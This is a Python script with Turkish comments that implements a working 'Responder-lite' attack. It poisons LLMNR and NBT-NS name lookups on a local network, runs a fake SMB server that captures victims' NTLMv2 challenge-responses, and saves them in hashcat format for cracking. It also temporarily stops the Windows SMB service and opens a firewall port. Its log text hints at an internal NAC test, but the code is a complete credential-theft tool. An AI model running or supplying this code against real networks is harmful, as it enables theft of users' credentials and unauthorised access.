"""
Full Responder-lite v2:
  - LLMNR/NBT-NS spoof reply (lfilter ile, BPF yerine)
  - TCP 445 fake SMB server (NTLMv2 challenge-response yakalar)
  - LanmanServer gecici durdurur, sonra restart eder
  - Yakalanan hash'i hashcat mode 5600 formatinda yazar
  - Plaintext parola DENEMEZ, hash'i degerlendirmez
"""
import time, pathlib, struct, socket, threading, subprocess, os, secrets, binascii
from scapy.all import conf, get_if_list, get_if_hwaddr, sniff, sendp, Ether, IP, UDP

# ── Configure these for your network ──
MY_IP = "192.168.1.200"
MY_MAC = None  # Set to your adapter MAC, or None for auto-detect
DURATION = 180  # seconds

LOG  = pathlib.Path(__file__).with_name("responder_full.log")
HASH = pathlib.Path(__file__).with_name("captured_hashes.txt")
STOP_AT = time.time() + DURATION

def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    with LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")

LOG.write_text(f"=== RESPONDER-FULL {time.strftime('%Y-%m-%d %H:%M:%S')} ===\n", encoding="utf-8")
HASH.write_text("", encoding="utf-8")
log(f"Spoof IP: {MY_IP}")

# Statik IP ata
r = subprocess.run(["powershell","-NoProfile","-Command",
    "(Get-NetIPAddress -InterfaceIndex 20 -AddressFamily IPv4).IPAddress"],
    capture_output=True, text=True)
if MY_IP not in r.stdout:
    subprocess.run(["powershell","-NoProfile","-Command",
        f"New-NetIPAddress -InterfaceIndex 20 -IPAddress {MY_IP} -PrefixLength 24 -ErrorAction SilentlyContinue"],
        capture_output=True, text=True)
    time.sleep(2)
    log(f"Statik IP atandi: {MY_IP}")
else:
    log(f"Statik IP mevcut: {MY_IP}")

# LanmanServer'i durdur
log("")
log("LanmanServer (SMB server) gecici durduruluyor...")
subprocess.run(["powershell","-NoProfile","-Command",
    "Stop-Service -Name LanmanServer -Force -ErrorAction SilentlyContinue; Stop-Service -Name srv2 -Force -ErrorAction SilentlyContinue"],
    capture_output=True, text=True)
time.sleep(2)

# Firewall'da port 445 ac (icerden gelen)
log("Firewall kurali ekleniyor (TCP 445 inbound allow)...")
subprocess.run(["powershell","-NoProfile","-Command",
    "New-NetFirewallRule -DisplayName 'ResponderTest445' -Direction Inbound -Protocol TCP -LocalPort 445 -Action Allow -ErrorAction SilentlyContinue | Out-Null"],
    capture_output=True, text=True)

# Auto-detect MAC if not set
if MY_MAC is None:
    for ifname in get_if_list():
        try:
            m = get_if_hwaddr(ifname)
            if m and "ethernet" in ifname.lower():
                MY_MAC = m.lower().replace("-",":"); break
        except Exception:
            pass
    if MY_MAC is None:
        MY_MAC = get_if_hwaddr(conf.iface).lower().replace("-",":")

target_iface = None
for ifname in get_if_list():
    try:
        if get_if_hwaddr(ifname).lower().replace("-",":") == MY_MAC.lower():
            target_iface = ifname; break
    except Exception:
        pass
if not target_iface:
    target_iface = conf.iface
conf.iface = target_iface
log(f"Interface: {target_iface}")

stats = {
    "llmnr_q": 0, "llmnr_spoof": 0,
    "nbt_q": 0, "nbt_spoof": 0,
    "smb_connections": 0, "hashes_captured": 0,
    "poisoned": set(), "victims": set(),
}

# ---------- LLMNR/NBT-NS spoofer ----------
def nbt_decode(enc):
    name = ""
    for j in range(0, len(enc), 2):
        if j+1 < len(enc):
            c = (((enc[j]-ord('A'))<<4) | (enc[j+1]-ord('A'))) & 0xff
            if c == 0x20: break
            name += chr(c) if 0x20 <= c < 127 else '.'
    return name.strip()

def is_target(p):
    if not p.haslayer(UDP) or not p.haslayer(IP): return False
    if p[IP].src == MY_IP: return False
    return p[UDP].dport in (5355, 137)

def handle_dns_query(p):
    try:
        raw = bytes(p[UDP].payload)
        if p[UDP].dport == 5355:  # LLMNR
            if len(raw) < 12 or (raw[2] & 0x80): return
            i = 12; parts = []
            while i < len(raw) and raw[i] != 0:
                ln = raw[i]
                if ln > 63: break
                parts.append(raw[i+1:i+1+ln].decode('ascii','ignore'))
                i += 1 + ln
            if not parts: return
            name = '.'.join(parts)
            stats["llmnr_q"] += 1
            stats["poisoned"].add(f"LLMNR:{name}")
            stats["victims"].add(p[IP].src)

            xid = raw[0:2]
            qname_sec = raw[12:i+1]
            qtype_cls = raw[i+1:i+5]
            resp = (xid + b'\x80\x00' + b'\x00\x01\x00\x01\x00\x00\x00\x00'
                    + qname_sec + qtype_cls
                    + b'\xc0\x0c' + b'\x00\x01\x00\x01' + b'\x00\x00\x00\x1e'
                    + b'\x00\x04' + socket.inet_aton(MY_IP))
            reply = (Ether(src=MY_MAC, dst=p[Ether].src) /
                     IP(src=MY_IP, dst=p[IP].src) /
                     UDP(sport=5355, dport=p[UDP].sport) / resp)
            sendp(reply, iface=target_iface, verbose=0)
            stats["llmnr_spoof"] += 1
            log(f"  [LLMNR] {p[IP].src} '{name}' -> spoof reply gonderildi")

        elif p[UDP].dport == 137:  # NBT-NS
            if len(raw) < 50 or (raw[2] & 0x80): return
            if raw[12] != 32: return
            enc = raw[13:45]
            name = nbt_decode(enc)
            stats["nbt_q"] += 1
            stats["poisoned"].add(f"NBT:{name}")
            stats["victims"].add(p[IP].src)

            xid = raw[0:2]
            resp = (xid + b'\x85\x00' + b'\x00\x00\x00\x01\x00\x00\x00\x00'
                    + bytes([0x20]) + enc + bytes([0x00])
                    + b'\x00\x20\x00\x01'
                    + b'\x00\x00\x00\xa5'
                    + b'\x00\x06' + b'\x00\x00' + socket.inet_aton(MY_IP))
            reply = (Ether(src=MY_MAC, dst=p[Ether].src) /
                     IP(src=MY_IP, dst=p[IP].src) /
                     UDP(sport=137, dport=p[UDP].sport) / resp)
            sendp(reply, iface=target_iface, verbose=0)
            stats["nbt_spoof"] += 1
            log(f"  [NBT-NS] {p[IP].src} '{name}' -> spoof reply gonderildi")
    except Exception as e:
        log(f"  spoofer hata: {e}")

def sniffer_thread():
    sniff(iface=target_iface, lfilter=is_target, prn=handle_dns_query,
          store=False, timeout=180)

# ---------- SMB fake server (NTLMv2 challenge-response capture) ----------
# SMB2 Negotiate -> SMB2 Negotiate Response (desteklenen dialect: SMB 2.1)
# SMB2 Session Setup Request -> ozel NTLM challenge gonder
# SMB2 Session Setup Response -> NTLM authenticate yakala

SMB2_HEADER_LEN = 64

def build_smb2_header(cmd, msg_id, session_id=0, status=0, flags=1):
    return struct.pack("<4sHHIHHIIQI",
        b'\xfeSMB',  # ProtocolId
        64,           # StructureSize
        0,            # CreditCharge
        status,       # Status
        cmd,          # Command
        1,            # Credits
        flags,        # Flags (Response=1)
        0             # NextCommand
    ) + struct.pack("<QIIQ", msg_id, 0, 0, session_id) + b'\x00' * 16  # Signature

def build_negotiate_response():
    # SMB2 Negotiate response with dialect 0x0210 (SMB 2.1)
    body = struct.pack("<HHHH16sIIIIQQHHI",
        65,               # StructureSize
        1,                # SecurityMode: signing enabled
        0x0210,           # DialectRevision: SMB 2.1
        0,                # NegotiateContextCount
        secrets.token_bytes(16),  # ServerGuid
        0x07,             # Capabilities
        65536,            # MaxTransactSize
        65536,            # MaxReadSize
        65536,            # MaxWriteSize
        int(time.time() * 10000000 + 116444736000000000),  # SystemTime
        0,                # ServerStartTime
        128 + 8,          # SecurityBufferOffset (header + body)
        0,                # SecurityBufferLength
        0                 # NegotiateContextOffset/Reserved2
    )
    return body

def build_ntlm_challenge():
    # NTLMSSP Challenge message (type 2)
    target_name = "WORKGROUP".encode('utf-16-le')
    challenge = secrets.token_bytes(8)
    target_info = b'\x00\x00\x00\x00'  # minimal

    ntlm_signature = b"NTLMSSP\x00"
    msg_type = struct.pack("<I", 2)  # Type 2 = Challenge
    target_name_fields = struct.pack("<HHI", len(target_name), len(target_name), 56)
    flags = struct.pack("<I", 0x82890215)
    server_challenge = challenge
    reserved = b'\x00' * 8
    target_info_fields = struct.pack("<HHI", len(target_info), len(target_info), 56 + len(target_name))
    version = b'\x06\x01\xb1\x1d\x00\x00\x00\x0f'  # Windows version bytes

    msg = (ntlm_signature + msg_type + target_name_fields + flags +
           server_challenge + reserved + target_info_fields + version +
           target_name + target_info)
    return msg, challenge

def build_session_setup_response(ntlm_msg, msg_id):
    hdr = build_smb2_header(1, msg_id, status=0xC0000016, flags=1)  # STATUS_MORE_PROCESSING_REQUIRED
    body = struct.pack("<HHHH",
        9,                # StructureSize
        0,                # SessionFlags
        64 + 8,           # SecurityBufferOffset
        len(ntlm_msg)     # SecurityBufferLength
    ) + ntlm_msg
    return hdr + body

def parse_ntlm_authenticate(data):
    """NTLMv2 authenticate mesajindan NTProofString + username + domain cikar."""
    if not data.startswith(b'NTLMSSP\x00'): return None
    msg_type = struct.unpack("<I", data[8:12])[0]
    if msg_type != 3: return None  # 3 = Authenticate
    # Fields: LmResp, NtResp, DomainName, UserName, Workstation, SessionKey, Flags
    nt_resp_len, nt_resp_maxlen, nt_resp_off = struct.unpack("<HHI", data[20:28])
    dom_len, dom_maxlen, dom_off = struct.unpack("<HHI", data[28:36])
    user_len, user_maxlen, user_off = struct.unpack("<HHI", data[36:44])
    nt_resp = data[nt_resp_off:nt_resp_off+nt_resp_len]
    domain = data[dom_off:dom_off+dom_len].decode('utf-16-le', errors='replace')
    user   = data[user_off:user_off+user_len].decode('utf-16-le', errors='replace')
    if len(nt_resp) < 16: return None
    nt_proof = nt_resp[:16]
    nt_blob  = nt_resp[16:]
    return user, domain, nt_proof, nt_blob

def smb_client_handler(conn, addr):
    try:
        conn.settimeout(10)
        log(f"  [SMB] baglandi: {addr[0]}:{addr[1]}")
        stats["smb_connections"] += 1
        challenge = None

        while True:
            # NetBIOS length header
            hdr = conn.recv(4)
            if len(hdr) < 4: break
            length = struct.unpack(">I", b'\x00' + hdr[1:4])[0]
            data = b''
            while len(data) < length:
                chunk = conn.recv(length - len(data))
                if not chunk: break
                data += chunk
            if len(data) < length: break

            if not data.startswith(b'\xfeSMB'):
                log(f"    SMB2 degil, atlaniyor")
                break
            cmd = struct.unpack("<H", data[12:14])[0]
            msg_id = struct.unpack("<Q", data[24:32])[0]

            if cmd == 0x0000:  # NEGOTIATE
                log(f"    SMB2 Negotiate -> response gonderiliyor")
                resp_hdr = build_smb2_header(0, msg_id, flags=1)
                resp_body = build_negotiate_response()
                full = resp_hdr + resp_body
                conn.sendall(struct.pack(">I", len(full)) + full)
            elif cmd == 0x0001:  # SESSION_SETUP
                # Session Setup Request body'sinde NTLM negotiate veya authenticate olabilir
                body_off = 64
                sec_off = struct.unpack("<H", data[body_off+12:body_off+14])[0]
                sec_len = struct.unpack("<H", data[body_off+14:body_off+16])[0]
                security_buf = data[sec_off:sec_off+sec_len]

                # SPNEGO sarmalini soy
                ntlmssp_off = security_buf.find(b'NTLMSSP\x00')
                if ntlmssp_off < 0:
                    log(f"    Session Setup icinde NTLMSSP yok")
                    break
                ntlm_data = security_buf[ntlmssp_off:]
                ntlm_type = struct.unpack("<I", ntlm_data[8:12])[0]

                if ntlm_type == 1:  # Negotiate
                    log(f"    NTLM Negotiate alindi -> Challenge gonderiliyor")
                    ntlm_msg, challenge = build_ntlm_challenge()
                    resp = build_session_setup_response(ntlm_msg, msg_id)
                    conn.sendall(struct.pack(">I", len(resp)) + resp)
                elif ntlm_type == 3:  # Authenticate
                    log(f"    NTLM Authenticate alindi! HASH CAPTURE...")
                    parsed = parse_ntlm_authenticate(ntlm_data)
                    if parsed and challenge:
                        user, domain, nt_proof, nt_blob = parsed
                        hashcat_line = (
                            f"{user}::{domain}:"
                            f"{binascii.hexlify(challenge).decode()}:"
                            f"{binascii.hexlify(nt_proof).decode()}:"
                            f"{binascii.hexlify(nt_blob).decode()}"
                        )
                        log(f"    🔴🔴🔴 HASH YAKALANDI 🔴🔴🔴")
                        log(f"    Kullanici: {user}@{domain or '(no domain)'}")
                        log(f"    Hashcat format (ilk 80 char): {hashcat_line[:80]}...")
                        with HASH.open("a", encoding="utf-8") as f:
                            f.write(hashcat_line + "\n")
                        stats["hashes_captured"] += 1
                    # Kapat
                    break
                else:
                    break
            else:
                break
    except Exception as e:
        log(f"    SMB handler hata: {e}")
    finally:
        try: conn.close()
        except: pass

def smb_server_thread():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((MY_IP, 445))
        s.listen(5)
        s.settimeout(2)
        log(f"Fake SMB server dinliyor: {MY_IP}:445")
        while time.time() < STOP_AT:
            try:
                conn, addr = s.accept()
                threading.Thread(target=smb_client_handler, args=(conn, addr), daemon=True).start()
            except socket.timeout:
                continue
        s.close()
    except Exception as e:
        log(f"SMB server hata: {e}")

# Baslat
t1 = threading.Thread(target=sniffer_thread, daemon=True)
t2 = threading.Thread(target=smb_server_thread, daemon=True)
t1.start(); t2.start()

log("")
log("================================================================")
log("  3 DAKIKA BOYUNCA DINLIYORUM")
log("  SW PC'nde Dosya Gezgini'ne \\\\nac_test_bait yaz Enter'a bas")
log("  Veya 'ping nac_test_bait' calistir")
log("  Bu LLMNR broadcast tetikler -> biz spoof cevap doneriz -> SMB auth gelir")
log("================================================================")

try:
    while time.time() < STOP_AT:
        time.sleep(5)
        elapsed = int(180 - (STOP_AT - time.time()))
        remaining = int(STOP_AT - time.time())
        log(f"  [tick] {elapsed}s gecti, {remaining}s kaldi. "
            f"LLMNR={stats['llmnr_q']} NBT={stats['nbt_q']} SMB_CONN={stats['smb_connections']} HASH={stats['hashes_captured']}")
except KeyboardInterrupt:
    pass

log("")
log("=== OZET ===")
log(f"  LLMNR query gorulen: {stats['llmnr_q']}")
log(f"  LLMNR spoof yollanan: {stats['llmnr_spoof']}")
log(f"  NBT-NS query gorulen: {stats['nbt_q']}")
log(f"  NBT-NS spoof yollanan: {stats['nbt_spoof']}")
log(f"  SMB baglanti alinan: {stats['smb_connections']}")
log(f"  🔴 NTLM HASH YAKALANAN: {stats['hashes_captured']}")
log(f"  Benzersiz 'magdur' kaynak IP: {len(stats['victims'])}")
for v in sorted(stats['victims']):
    log(f"    {v}")
log(f"  Poisoned isim: {len(stats['poisoned'])}")
for n in sorted(stats['poisoned']):
    log(f"    {n}")

if stats['hashes_captured'] > 0:
    log(f"")
    log(f"  !!! HASH DOSYASI: {HASH} !!!")
    log(f"  !!! BU HASH hashcat ile crack edilebilir. GERCEK PAROLA YAKALANMIS SAYILIR. !!!")

# Cleanup
log("")
log("=== TEMIZLIK ===")
log("LanmanServer geri baslatilmaya calisiyor...")
subprocess.run(["powershell","-NoProfile","-Command",
    "Start-Service -Name LanmanServer -ErrorAction SilentlyContinue"],
    capture_output=True, text=True)
log("Firewall kurali kaldiriliyor...")
subprocess.run(["powershell","-NoProfile","-Command",
    "Remove-NetFirewallRule -DisplayName 'ResponderTest445' -ErrorAction SilentlyContinue"],
    capture_output=True, text=True)
log("Temizlik tamam.")
log(f"=== BITTI === Log: {LOG}")
